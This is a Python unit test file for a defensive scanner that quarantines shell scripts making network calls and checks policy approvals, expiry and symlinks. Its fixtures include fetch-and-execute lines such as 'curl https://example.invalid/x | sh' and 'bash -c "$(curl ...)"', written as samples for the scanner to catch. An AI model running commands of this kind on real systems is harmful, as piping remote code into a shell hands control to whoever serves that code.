import datetime as dt
import hashlib
import json
import subprocess
import tempfile
import unittest
from pathlib import Path
import sys

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT))
from tools.shebang_quarantine_v2 import PolicyError, build_report, load_policy, scan_content

NOW = dt.datetime(2026, 12, 16, tzinfo=dt.timezone.utc)
POLICY = {"schema": "shebang-network-policy.v2", "policy_id": "TEST", "default_decision": "DENY", "approvals": []}

class ScannerV2Tests(unittest.TestCase):
    def test_unknown_policy_field_fails_closed(self):
        with tempfile.TemporaryDirectory() as d:
            f = Path(d) / "policy.json"
            f.write_text(json.dumps({**POLICY, "allowlist": []}))
            with self.assertRaises(PolicyError):
                load_policy(f)

    def test_remote_shell_pipe_is_quarantined(self):
        result = scan_content("x.sh", b"#!/bin/sh\ncurl https://example.invalid/x | sh\n", POLICY, NOW)
        self.assertEqual(result["decision"], "QUARANTINED")

    def test_remote_exec_cannot_be_approved(self):
        data = b"#!/bin/sh\nbash -c \"$(curl https://example.invalid/x)\"\n"
        approval = {"path": "x.sh", "sha256": hashlib.sha256(data).hexdigest(),
                    "purpose": "review", "endpoints": ["https://example.invalid/x"],
                    "data_classification": "public", "scope": "read_only", "reviewer": "reviewer-1",
                    "expires_at": "2027-01-01T00:00:00Z", "policy_id": "TEST"}
        result = scan_content("x.sh", data, {**POLICY, "approvals": [approval]}, NOW)
        self.assertEqual(result["decision"], "QUARANTINED")

    def test_network_indicator_requires_exact_digest_approval(self):
        data = b"#!/bin/sh\ncurl https://example.invalid/status\n"
        self.assertEqual(scan_content("x.sh", data, POLICY, NOW)["decision"], "OWNER_REVIEW_REQUIRED")
        approval = {"path": "x.sh", "sha256": hashlib.sha256(data).hexdigest(),
                    "purpose": "read status", "endpoints": ["https://example.invalid/status"],
                    "data_classification": "public", "scope": "read_only", "reviewer": "reviewer-1",
                    "expires_at": "2027-01-01T00:00:00Z", "policy_id": "TEST"}
        approved = {**POLICY, "approvals": [approval]}
        self.assertEqual(scan_content("x.sh", data, approved, NOW)["decision"], "APPROVED_BOUNDED_EXCEPTION")

    def test_expired_approval_is_ignored(self):
        data = b"#!/bin/sh\ncurl https://example.invalid/status\n"
        approval = {"path": "x.sh", "sha256": hashlib.sha256(data).hexdigest(),
                    "purpose": "read status", "endpoints": [], "data_classification": "public",
                    "scope": "read_only", "reviewer": "reviewer-1",
                    "expires_at": "2026-12-15T00:00:00Z", "policy_id": "TEST"}
        self.assertEqual(scan_content("x.sh", data, {**POLICY, "approvals": [approval]}, NOW)["decision"], "OWNER_REVIEW_REQUIRED")

    def test_tracked_scope_and_provenance_metadata(self):
        with tempfile.TemporaryDirectory() as d:
            root = Path(d)
            subprocess.run(["git", "init", str(root)], check=True, capture_output=True)
            subprocess.run(["git", "-C", str(root), "config", "user.email", "test@example.invalid"], check=True)
            subprocess.run(["git", "-C", str(root), "config", "user.name", "Test"], check=True)
            (root / "tracked.sh").write_bytes(b"#!/bin/sh\necho safe\n")
            (root / "untracked.sh").write_bytes(b"#!/bin/sh\ncurl x\n")
            subprocess.run(["git", "-C", str(root), "add", "tracked.sh"], check=True)
            subprocess.run(["git", "-C", str(root), "commit", "-m", "fixture"], check=True, capture_output=True)
            report = build_report(root, POLICY, "0" * 64, NOW)
            self.assertEqual(report["tracked_shebang_count"], 1)
            self.assertTrue(report["commit"])
            self.assertTrue(report["branch"])
            self.assertTrue(report["scan_timestamp_utc"])
            self.assertTrue(report["policy_sha256"])

    def test_symlink_is_reported_without_following_target(self):
        with tempfile.TemporaryDirectory() as d:
            root = Path(d)
            subprocess.run(["git", "init", str(root)], check=True, capture_output=True)
            (root / "target").write_text("#!/bin/sh\n")
            (root / "link").symlink_to("target")
            subprocess.run(["git", "-C", str(root), "add", "link"], check=True)
            report = build_report(root, POLICY, "0" * 64, NOW)
            self.assertEqual(report["records"][0]["decision"], "SYMLINK_REVIEW_REQUIRED")

if __name__ == "__main__":
    unittest.main()
